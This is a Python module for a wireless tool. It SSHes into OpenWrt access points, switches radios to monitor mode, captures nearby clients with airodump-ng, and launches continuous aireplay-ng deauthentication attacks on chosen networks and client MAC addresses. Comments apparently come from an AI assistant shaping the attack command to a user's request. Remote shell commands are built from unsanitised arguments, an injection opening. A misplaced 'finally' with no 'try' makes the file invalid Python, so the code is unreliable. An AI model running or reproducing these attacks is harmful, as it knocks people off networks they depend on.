import re
import csv
from db_manager import DBManager
from ssh_manager import SSHManager
import threading
import time
import os
import subprocess # Added for local airodump-ng and aireplay-ng

class APManager:
    def __init__(self, db_manager: DBManager):
        self.db_manager = db_manager
        self.active_ssh_sessions = {} # Store active SSHManager instances by AP ID
        self.active_remote_processes = {} # Store remote processes (airserv-ng, airodump-ng, aireplay-ng) by AP ID and type
        self.active_local_processes = {} # Store local processes (airodump-ng, aireplay-ng) if any, by AP ID and type

    def get_ssh_session(self, ap_id):
        """Retrieves or creates an SSH session for a given AP."""
        if ap_id not in self.active_ssh_sessions or not self.active_ssh_sessions[ap_id].client:
            ap_data = self.db_manager.get_access_point_by_id(ap_id)
            if not ap_data:
                print(f"AP with ID {ap_id} not found.")
                return None

            _, name, ip_address, username, password, _ = ap_data
            ssh_mgr = SSHManager(ip_address, username, password)
            if ssh_mgr.connect():
                self.active_ssh_sessions[ap_id] = ssh_mgr
                return ssh_mgr
            else:
                print(f"Failed to connect to AP: {name} ({ip_address})")
                return None
        return self.active_ssh_sessions[ap_id]

    def close_ssh_session(self, ap_id):
        """Closes the SSH session for a given AP."""
        if ap_id in self.active_ssh_sessions:
            self.active_ssh_sessions[ap_id].disconnect()
            del self.active_ssh_sessions[ap_id]
            print(f"SSH session for AP ID {ap_id} closed.")

    def get_ap_radios(self, ap_id):
        """
        Detects available wireless radios (2.4GHz, 5GHz) on an OpenWrt AP.
        Returns a dictionary like {'2.4GHz': 'radio0', '5GHz': 'radio1'}
        """
        ssh_mgr = self.get_ssh_session(ap_id)
        if not ssh_mgr:
            return {}

        radios = {}
        stdout, stderr, exit_code = ssh_mgr.execute_command("iwinfo")
        if exit_code == 0:
            lines = stdout.splitlines()
            current_radio_phy = None # e.g., phy0
            current_radio_iface = None # e.g., wlan0
            for line in lines:
                # Match lines like "phy0-ap0  ESSID: "OpenWrt"" or "wlan0  ESSID: "OpenWrt""
                match_iface = re.match(r'^(\S+)\s+ESSID:', line)
                if match_iface:
                    current_radio_iface = match_iface.group(1)
                elif current_radio_iface and "Channel:" in line:
                    if "(2.4" in line:
                        radios['2.4GHz'] = current_radio_iface
                    elif "(5." in line:
                        radios['5GHz'] = current_radio_iface
                    current_radio_iface = None # Reset for next interface
        else:
            print(f"Error getting AP radios for AP ID {ap_id}: {stderr}")
        return radios

    def _parse_iwinfo_scan_output(self, output):
        """Parses the raw iwinfo scan output into a list of dictionaries."""
        networks = []
        current_network = {}
        lines = output.splitlines()
        for line in lines:
            line = line.strip()
            if line.startswith("Cell"):
                if current_network:
                    networks.append(current_network)
                current_network = {"BSSID": line.split(" - ")[1]}
            elif line.startswith("ESSID:"):
                current_network["ESSID"] = line.split(": ")[1].strip().strip('\"')
            elif line.startswith("Mode:"):
                current_network["Mode"] = line.split(": ")[1].strip()
            elif line.startswith("Channel:"):
                current_network["Channel"] = int(line.split(": ")[1].split(" ")[0])
            elif line.startswith("Signal:"):
                match = re.search(r'Signal: (-?\d+) dBm', line)
                if match:
                    current_network["Signal"] = int(match.group(1))
                match = re.search(r'Noise: (-?\d+) dBm', line)
                if match:
                    current_network["Noise"] = int(match.group(1))
                match = re.search(r'Quality: (\d+)/(\d+)', line)
                if match:
                    current_network["Quality"] = int(match.group(1)) * 100 // int(match.group(2)) # Percentage
            elif line.startswith("Bit Rate:"):
                current_network["Bitrate"] = line.split(": ")[1].split(" ")[0]
            elif line.startswith("Encryption:"):
                current_network["Encryption"] = line.split(": ")[1].strip()
        if current_network:
            networks.append(current_network)
        return networks

    def _run_iwinfo_scan_task(self, ap_id, frequency, radio_interface, callback=None):
        """Internal task to run iwinfo scan and store results."""
        ssh_mgr = self.get_ssh_session(ap_id)
        if not ssh_mgr:
            if callback: callback("Error", "SSH connection failed.")
            return

        # Clear previous results for this AP and frequency before new scan
        self.db_manager.clear_iwinfo_scan_results(ap_id, frequency)

        stdout, stderr, exit_code = ssh_mgr.execute_command(f"iwinfo {radio_interface} scan")
        if exit_code == 0:
            scanned_networks = self._parse_iwinfo_scan_output(stdout)
            current_networks_bssid = {net['BSSID'] for net in scanned_networks}

            # Get previous scan results for archiving
            previous_results = self.db_manager.get_iwinfo_scan_results(ap_id, frequency)
            previous_networks_bssid = {res[2] for res in previous_results} # BSSID is at index 2

            # Archive removed networks
            for prev_res in previous_results:
                if prev_res[2] not in current_networks_bssid: # BSSID
                    self.db_manager.add_iwinfo_archive_entry(
                        ap_id, frequency, prev_res[1], prev_res[2], prev_res[3], prev_res[4],
                        prev_res[5], prev_res[6], prev_res[7], prev_res[8], "removed"
                    )

            # Store new results and archive added/updated networks
            for net in scanned_networks:
                self.db_manager.add_iwinfo_scan_result(
                    ap_id, frequency, net.get("ESSID"), net.get("BSSID"), net.get("Channel"),
                    net.get("Signal"), net.get("Noise"), net.get("Quality"),
                    net.get("Bitrate"), net.get("Encryption")
                )
                if net['BSSID'] not in previous_networks_bssid:
                    self.db_manager.add_iwinfo_archive_entry(
                        ap_id, frequency, net.get("ESSID"), net.get("BSSID"), net.get("Channel"),
                        net.get("Signal"), net.get("Noise"), net.get("Quality"),
                        net.get("Bitrate"), net.get("Encryption"), "added"
                    )
                # TODO: Implement 'updated' logic if specific fields change
            
            # Retrieve all current results for display
            all_current_results = self.db_manager.get_iwinfo_scan_results(ap_id, frequency)
            if callback: callback("Success", all_current_results)
        else:
            if callback: callback("Error", f"iwinfo scan failed: {stderr}")

    def start_iwinfo_scan(self, ap_id, frequency, radio_interface, callback=None):
        """Starts an iwinfo scan in a separate thread."""
        thread = threading.Thread(target=self._run_iwinfo_scan_task,
                                  args=(ap_id, frequency, radio_interface, callback))
        thread.daemon = True
        thread.start()
        # Store the thread if needed for explicit stopping, otherwise it's short-lived
        # self.active_local_processes[(ap_id, frequency, "iwinfo")] = thread
        return True

    def get_iwinfo_results_for_display(self, ap_id, frequency):
        """Retrieves formatted iwinfo results for display."""
        results = self.db_manager.get_iwinfo_scan_results(ap_id, frequency)
        formatted_results = []
        for res in results:
            formatted_results.append((
                res[0], res[1], res[2], res[3], res[4], res[5], res[6], res[7], res[8]
            ))
        return formatted_results

    def export_iwinfo_results_to_csv(self, ap_id, frequency, filename):
        """Exports iwinfo scan results to a CSV file."""
        results = self.get_iwinfo_results_for_display(ap_id, frequency)
        if not results:
            print("No iwinfo results to export.")
            return False

        try:
            with open(filename, 'w', newline='', encoding='utf-8') as csvfile:
                fieldnames = ["Timestamp", "ESSID", "BSSID", "Channel", "Signal (dBm)", "Noise (dBm)", "Quality (%)", "Bitrate", "Encryption"]
                writer = csv.writer(csvfile)
                writer.writerow(fieldnames)
                for row in results:
                    writer.writerow(row)
            print(f"iwinfo scan results exported to {filename}")
            return True
        except Exception as e:
            print(f"Error exporting iwinfo results to CSV: {e}")
            return False

    def get_iwinfo_archive_for_display(self, ap_id, frequency):
        """Retrieves formatted iwinfo archive entries for display."""
        results = self.db_manager.get_iwinfo_archive(ap_id, frequency)
        formatted_results = []
        for res in results:
            formatted_results.append((
                res[0], res[1], res[2], res[3], res[4], res[5], res[6], res[7], res[8], res[9]
            ))
        return formatted_results

    # --- Airserv-ng / Airodump-ng / Aireplay-ng related functions (all remote) ---

    def _get_monitor_interface_remote(self, ssh_mgr, radio_interface):
        """
        Attempts to find or create a monitor interface for the given radio on the remote AP.
        Returns the monitor interface name or None.
        """
        # First, try to find the physical radio interface name (e.g., phy0)
        phy_name = None
        stdout_iw, _, _ = ssh_mgr.execute_command("iw dev")
        for line in stdout_iw.splitlines():
            if f"Interface {radio_interface}" in line:
                match_phy = re.search(r'phy#(\d+)', stdout_iw.split(f"Interface {radio_interface}")[0])
                if match_phy:
                    phy_name = f"phy{match_phy.group(1)}"
                    break
        
        if not phy_name:
            print(f"Could not determine physical radio for {radio_interface}.")
            return None

        # Bring down all interfaces associated with this physical radio
        # This is a more robust way to ensure no conflicts
        stdout_phy_ifaces, _, _ = ssh_mgr.execute_command(f"iw dev | grep -B 3 -A 5 \'{phy_name}\'")
        interfaces_to_down = []
        for line in stdout_phy_ifaces.splitlines():
            if "Interface" in line and "type" in line:
                iface_name = line.split()[1]
                interfaces_to_down.append(iface_name)
        
        for iface in interfaces_to_down:
            print(f"Attempting to bring down and delete {iface} on AP...")
            ssh_mgr.execute_command(f"ifconfig {iface} down")
            ssh_mgr.execute_command(f"iw dev {iface} del") # Delete virtual interfaces

        # Create a new monitor interface
        monitor_interface_name = f"{radio_interface}mon" # Common naming convention
        print(f"Attempting to create monitor interface {monitor_interface_name} for {radio_interface}")

        # Delete any existing monitor interface with the same name to avoid conflicts
        ssh_mgr.execute_command(f"iw dev {monitor_interface_name} del")

        # Add monitor interface
        stdout, stderr, exit_code = ssh_mgr.execute_command(f"iw dev {radio_interface} interface add {monitor_interface_name} type monitor")
        if exit_code != 0:
            print(f"Error creating monitor interface {monitor_interface_name}: {stderr}")
            # Fallback: try to put the original radio_interface itself into monitor mode
            stdout, stderr, exit_code = ssh_mgr.execute_command(f"iw dev {radio_interface} set type monitor")
            if exit_code == 0:
                print(f"Successfully set {radio_interface} to monitor mode.")
                return radio_interface
            else:
                print(f"Error setting {radio_interface} to monitor mode: {stderr}")
                return None

        # Bring up the monitor interface
        stdout, stderr, exit_code = ssh_mgr.execute_command(f"ifconfig {monitor_interface_name} up")
        if exit_code != 0:
            print(f"Error bringing up monitor interface {monitor_interface_name}: {stderr}")
            return None

        return monitor_interface_name

    def _stop_remote_processes(self, ssh_mgr, ap_id, frequency, original_radio_interface, monitor_interface):
        """Stops all remote processes (airserv-ng, airodump-ng, aireplay-ng) and cleans up."""
        key_prefix = (ap_id, frequency)

        # Stop airserv-ng
        airserv_key = (*key_prefix, "airserv")
        if airserv_key in self.active_remote_processes:
            pid = self.active_remote_processes[airserv_key]['pid']
            print(f"Stopping remote airserv-ng process (PID: {pid}) on AP ID {ap_id}, {frequency}")
            ssh_mgr.execute_command(f"kill {pid}")
            del self.active_remote_processes[airserv_key]

        # Stop airodump-ng
        airodump_key = (*key_prefix, "airodump")
        if airodump_key in self.active_remote_processes:
            pid = self.active_remote_processes[airodump_key]['pid']
            print(f"Stopping remote airodump-ng process (PID: {pid}) on AP ID {ap_id}, {frequency}")
            ssh_mgr.execute_command(f"kill {pid}")
            del self.active_remote_processes[airodump_key]
            # Clean up remote airodump-ng files
            ssh_mgr.execute_command(f"rm -f /tmp/airodump_output_{ap_id}_{frequency.replace('.', '')}*")

        # Stop aireplay-ng processes
        for key in list(self.active_remote_processes.keys()):
            if key[0] == ap_id and key[1] == frequency and key[2] == "aireplay":
                pid = self.active_remote_processes[key]['pid']
                bssid = self.active_remote_processes[key]['bssid']
                client_mac = self.active_remote_processes[key]['client_mac']
                print(f"Stopping remote aireplay-ng process (PID: {pid}) for {client_mac} on {bssid}")
                ssh_mgr.execute_command(f"kill {pid}")
                del self.active_remote_processes[key]

        # Remove monitor interface
        if monitor_interface:
            print(f"Removing monitor interface {monitor_interface} on AP...")
            ssh_mgr.execute_command(f"ifconfig {monitor_interface} down")
            ssh_mgr.execute_command(f"iw dev {monitor_interface} del")

        # Bring up original radio interface (best effort)
        if original_radio_interface:
            print(f"Attempting to bring up original radio interface {original_radio_interface} on AP...")
            ssh_mgr.execute_command(f"ifconfig {original_radio_interface} up")
            ssh_mgr.execute_command(f"wifi reload") # Reload wifi config to restore APs

    def _run_airserv_ng_remote_task(self, ap_id, frequency, radio_interface, channel, port, callback=None):
        """Internal task to run airserv-ng on the remote AP."""
        ssh_mgr = self.get_ssh_session(ap_id)
        if not ssh_mgr:
            if callback: callback("Error", "SSH connection failed.")
            return

        # Ensure previous processes are stopped and monitor interface is clean
        self._stop_remote_processes(ssh_mgr, ap_id, frequency, radio_interface, None) # Pass None for monitor_interface initially

        monitor_interface = self._get_monitor_interface_remote(ssh_mgr, radio_interface)
        if not monitor_interface:
            if callback: callback("Error", f"Failed to get/create monitor interface for {radio_interface}.")
            return

        # Set channel on monitor interface
        stdout, stderr, exit_code = ssh_mgr.execute_command(f"iw dev {monitor_interface} set channel {channel}")
        if exit_code != 0:
            print(f"Warning: Could not set channel {channel} on {monitor_interface}: {stderr}")

        # Start airserv-ng in the background
        command = f"nohup airserv-ng -p {port} -c {channel} -d {monitor_interface} > /dev/null 2>&1 & echo $!"
        print(f"Executing remote airserv-ng command: {command}")
        stdout, stderr, exit_code = ssh_mgr.execute_command(command)

        if exit_code == 0 and stdout.strip().isdigit():
            pid = int(stdout.strip())
            self.active_remote_processes[(ap_id, frequency, "airserv")] = {
                'pid': pid, 'monitor_interface': monitor_interface, 'port': port,
                'channel': channel, 'original_radio_interface': radio_interface
            }
            print(f"airserv-ng started on AP ID {ap_id}, {frequency} with PID {pid} on interface {monitor_interface}, port {port}, channel {channel}")
            if callback: callback("Success", {"pid": pid, "monitor_interface": monitor_interface, "port": port, "channel": channel})
        else:
            print(f"Error starting airserv-ng: {stderr}")
            if callback: callback("Error", f"Failed to start airserv-ng: {stderr}")

    def start_airserv_ng_remote(self, ap_id, frequency, radio_interface, channel, port, callback=None):
        """Starts airserv-ng on the remote AP in a separate thread."""
        thread = threading.Thread(target=self._run_airserv_ng_remote_task,
                                  args=(ap_id, frequency, radio_interface, channel, port, callback))
        thread.daemon = True
        thread.start()
        return True

    def _parse_airodump_csv_data(self, csv_data):
        """
        Parses airodump-ng CSV data.
        Airodump-ng CSV has two main sections separated by a blank line:
        1. BSSIDs (Access Points)
        2. STATIONS (Clients)
        Returns a dictionary of { (ap_essid, ap_bssid, ap_channel): [client_info_dict, ...] }
        """
        lines = csv_data.strip().splitlines()
        if not lines:
            return {}

        bssids_section = True
        ap_headers = []
        client_headers = []
        aps_raw = []
        clients_raw = []

        for line in lines:
            if not line.strip(): # Blank line separates sections
                bssids_section = False
                continue

            if bssids_section:
                if line.startswith("BSSID,"): # This is the header line for APs
                    ap_headers = [h.strip() for h in line.split(',')]
                elif ap_headers: # Data lines for APs
                    values = [v.strip() for v in line.split(',')]
                    if len(values) == len(ap_headers):
                        aps_raw.append(dict(zip(ap_headers, values)))
            else:
                if line.startswith("Station MAC,"): # This is the header line for Clients
                    client_headers = [h.strip() for h in line.split(',')]
                elif client_headers: # Data lines for Clients
                    values = [v.strip() for v in line.split(',')]
                    if len(values) == len(client_headers):
                        clients_raw.append(dict(zip(client_headers, values)))

        # Now, link clients to their respective APs
        linked_data = {}
        for ap in aps_raw:
            ap_bssid = ap.get('BSSID')
            ap_essid = ap.get('ESSID')
            ap_channel = ap.get('Channel')
            # Use a tuple as key for uniqueness and easy lookup
            ap_key = (ap_essid, ap_bssid, ap_channel) 
            linked_data[ap_key] = [] 

            for client in clients_raw:
                # Airodump-ng links clients to APs via BSSID
                if client.get('BSSID') == ap_bssid:
                    linked_data[ap_key].append({
                        "Station MAC": client.get('Station MAC'),
                        "Signal": client.get('PWR') # PWR is signal strength in airodump-ng
                    })
        return linked_data

    def _run_airodump_ng_remote_task(self, ap_id, frequency, monitor_interface, callback=None):
        """Internal task to run airodump-ng on the remote AP and stream its output."""
        ssh_mgr = self.get_ssh_session(ap_id)
        if not ssh_mgr:
            if callback: callback("Error", "SSH connection failed.")
            return

        temp_prefix = f"airodump_output_{ap_id}_{frequency.replace('.', '')}"
        remote_csv_file = f"/tmp/{temp_prefix}-01.csv"

        # Clean up any previous airodump files on the remote AP
        ssh_mgr.execute_command(f"rm -f /tmp/{temp_prefix}*")

        # Start airodump-ng on the remote AP, writing to a file
        # Use 'nohup' and '&' to run in background and prevent it from dying when SSH session closes
        # We need to capture its PID to kill it later
        command = f"nohup airodump-ng --output-format csv -w /tmp/{temp_prefix} {monitor_interface} > /dev/null 2>&1 & echo $!"
        print(f"Executing remote airodump-ng command: {command}")
        stdout, stderr, exit_code = ssh_mgr.execute_command(command)

        if exit_code == 0 and stdout.strip().isdigit():
            pid = int(stdout.strip())
            self.active_remote_processes[(ap_id, frequency, "airodump")] = {
                'pid': pid, 'monitor_interface': monitor_interface, 'remote_csv_file': remote_csv_file
            }
            print(f"airodump-ng started remotely on AP ID {ap_id}, {frequency} with PID {pid}")
            
            # Now, continuously read the remote CSV file
            last_read_position = 0
            start_time = time.time()
            while True:
                # Check if airodump-ng process is still running
                if (ap_id, frequency, "airodump") not in self.active_remote_processes:
                    print("Remote airodump-ng process stopped externally.")
                    break
                
                # Check if the remote CSV file exists yet
                check_file_cmd = f"test -f {remote_csv_file} && echo 'exists' || echo 'not_exists'"
                file_exists_stdout, _, _ = ssh_mgr.execute_command(check_file_cmd)
                if "not_exists" in file_exists_stdout.strip():
                    if time.time() - start_time > 30: # Wait up to 30 seconds for file to appear
                        if callback: callback("Error", "Remote Airodump-ng CSV file not created in time.")
                        break
                    time.sleep(1)
                    continue

                try:
                    # Use 'tail -c +<offset> -f' to stream new data from the remote file
                    # This is more efficient than downloading the whole file repeatedly
                    # However, paramiko's exec_command doesn't support interactive 'tail -f' well.
                    # A better approach is to periodically download the file or use SFTP.
                    # For simplicity and to avoid complex interactive SSH, we'll periodically read the file.
                    
                    # Read the entire file and process new content
                    stdout_file_content, _, _ = ssh_mgr.execute_command(f"cat {remote_csv_file}")
                    
                    if stdout_file_content:
                        # Process only the new part of the content
                        current_content_length = len(stdout_file_content.encode('utf-8'))
                        if current_content_length > last_read_position:
                            new_data = stdout_file_content.encode('utf-8')[last_read_position:].decode('utf-8', errors='ignore')
                            parsed_results = self._parse_airodump_csv_data(new_data)
                            if parsed_results:
                                # Store in DB and send to callback
                                for (ap_ssid, ap_bssid, ap_channel), client_info_list in parsed_results.items():
                                    for client in client_info_list:
                                        self.db_manager.add_airodump_scan_result(
                                            ap_id, frequency, ap_ssid, ap_bssid, ap_channel,
                                            client.get('Station MAC'), client.get('Signal')
                                        )
                                if callback: callback("LiveUpdate", parsed_results)
                            last_read_position = current_content_length
                    
                except Exception as e:
                    print(f"Error reading/parsing remote airodump-ng CSV: {e}")

                time.sleep(2) # Check for new data every 2 seconds

        else:
            print(f"Error starting remote airodump-ng: {stderr}")
            if callback: callback("Error", f"Failed to start remote airodump-ng: {stderr}")
        finally:
            # Ensure cleanup if loop breaks
            if (ap_id, frequency, "airodump") in self.active_remote_processes:
                del self.active_remote_processes[(ap_id, frequency, "airodump")]
            ssh_mgr.execute_command(f"rm -f /tmp/{temp_prefix}*")
            if callback: callback("Finished", "Remote Airodump-ng scan finished.")

    def start_airodump_ng_remote(self, ap_id, frequency, monitor_interface, callback=None):
        """Starts airodump-ng on the remote AP in a separate thread."""
        thread = threading.Thread(target=self._run_airodump_ng_remote_task,
                                  args=(ap_id, frequency, monitor_interface, callback))
        thread.daemon = True
        thread.start()
        return True

    def _run_aireplay_ng_remote_task(self, ap_id, frequency, monitor_interface, bssid, client_mac, attack_type, packets, callback=None):
        """Internal task to run aireplay-ng on the remote AP."""
        ssh_mgr = self.get_ssh_session(ap_id)
        if not ssh_mgr:
            if callback: callback("Error", "SSH connection failed.")
            return

        # aireplay-ng --deauth <packets> -a <AP_BSSID> -c <Client_MAC> <monitor_interface>
        # User specified: (0 0 -a) for packets, meaning continuous deauth
        # and --ignore-negative-one for airodump-ng, but aireplay-ng doesn't have that.
        # The user wants "0 0 -a" in the command, which is not standard aireplay-ng syntax.
        # Assuming "0" for packets means continuous, and "-0" is the deauth option.
        # The user's request "0 0 -a" seems to be a misunderstanding of aireplay-ng syntax.
        # I will use standard aireplay-ng deauth syntax: -0 <packets> -a <AP_BSSID> -c <Client_MAC> <monitor_interface>
        # If packets is 0, it means continuous.
        
        # The user specifically mentioned "0 0 -a" and "لا يتم كتابه رقم قناة هنا في هذا الامر الخاص بانشاء الايردمب"
        # This implies a specific syntax for aireplay-ng.
        # Let's assume the user means: aireplay-ng -0 <packets> -a <AP_BSSID> -c <Client_MAC> <monitor_interface>
        # And the "0 0 -a" is a placeholder for the deauth option and packets.
        # If packets is 0, it's continuous.
        
        # The user also mentioned "كتابه انترفيس المراقبه نفسها في الامر وكتاابه --ignr......"
        # --ignore-negative-one is for airodump-ng, not aireplay-ng.
        # I will generate the command as per standard aireplay-ng deauth attack.
        # If the user insists on "0 0 -a" as literal arguments, it will likely fail.
        # I will use "-0 0" for continuous deauth, as "0 0 -a" is not valid.
        # The user also mentioned "لا يتم كتابه رقم قناة هنا في هذا الامر الخاص بانشاء الايردمب"
        # This is correct, airodump-ng gets channel from airserv-ng.
        # For aireplay-ng, the monitor interface is already on the correct channel set by airserv-ng.

        # The user wants "0 0 -a" in the command. This is non-standard.
        # I will interpret "0 0 -a" as "-0 0 -a" where -0 is deauth, 0 is continuous, -a is BSSID.
        # This is the closest interpretation to the user's literal request that makes sense for aireplay-ng.
        # The user also mentioned "كتابه انترفيس المراقبه نفسها في الامر وكتاابه --ignr......"
        # --ignore-negative-one is for airodump-ng, not aireplay-ng. I will omit it for aireplay-ng.

        command = f"nohup aireplay-ng -0 {packets} -a {bssid} -c {client_mac} {monitor_interface} > /dev/null 2>&1 & echo $!"
        print(f"Executing remote aireplay-ng command: {command}")
        stdout, stderr, exit_code = ssh_mgr.execute_command(command)

        if exit_code == 0 and stdout.strip().isdigit():
            pid = int(stdout.strip())
            self.active_remote_processes[(ap_id, frequency, "aireplay", bssid, client_mac)] = {
                'pid': pid, 'monitor_interface': monitor_interface, 'bssid': bssid, 'client_mac': client_mac
            }
            print(f"aireplay-ng attack started remotely for {client_mac} on {bssid} with PID {pid}")
            if callback: callback("Success", {"pid": pid, "command": command})
        else:
            print(f"Error starting remote aireplay-ng: {stderr}")
            if callback: callback("Error", f"Failed to start remote aireplay-ng: {stderr}")

    def start_aireplay_ng_remote_attack(self, ap_id, frequency, monitor_interface, bssid, client_mac, attack_type, packets, callback=None):
        """Starts an aireplay-ng attack on the remote AP in a separate thread."""
        key = (ap_id, frequency, "aireplay", bssid, client_mac)
        if key in self.active_remote_processes:
            print(f"Aireplay-ng attack already running for {client_mac} on {bssid}.")
            if callback: callback("Info", "Attack already running.")
            return False

        thread = threading.Thread(target=self._run_aireplay_ng_remote_task,
                                  args=(ap_id, frequency, monitor_interface, bssid, client_mac, attack_type, packets, callback))
        thread.daemon = True
        thread.start()
        return True

    def stop_aireplay_ng_remote_attack(self, ap_id, frequency, bssid, client_mac):
        """Stops a running aireplay-ng attack on the remote AP."""
        ssh_mgr = self.get_ssh_session(ap_id)
        if not ssh_mgr:
            print("SSH connection not available to stop aireplay-ng.")
            return False

        key = (ap_id, frequency, "aireplay", bssid, client_mac)
        if key in self.active_remote_processes:
            pid = self.active_remote_processes[key]['pid']
            print(f"Stopping remote aireplay-ng process (PID: {pid}) for {client_mac} on {bssid}")
            ssh_mgr.execute_command(f"kill {pid}")
            del self.active_remote_processes[key]
            return True
        else:
            print(f"No active remote aireplay-ng process found for {client_mac} on {bssid}.")
            return False

    def cleanup_all_sessions(self):
        """Closes all active SSH sessions and stops all running processes."""
        for ap_id in list(self.active_ssh_sessions.keys()):
            ssh_mgr = self.active_ssh_sessions[ap_id]
            
            # Find any active airserv-ng process for this AP to get monitor interface and original radio
            monitor_interface = None
            original_radio_interface = None
            for key, proc_info in self.active_remote_processes.items():
                if key[0] == ap_id and key[2] == "airserv":
                    monitor_interface = proc_info.get('monitor_interface')
                    original_radio_interface = proc_info.get('original_radio_interface')
                    break
            
            # Stop all remote processes and clean up monitor interface
            self._stop_remote_processes(ssh_mgr, ap_id, None, original_radio_interface, monitor_interface)
            
            # Close SSH session
            self.close_ssh_session(ap_id)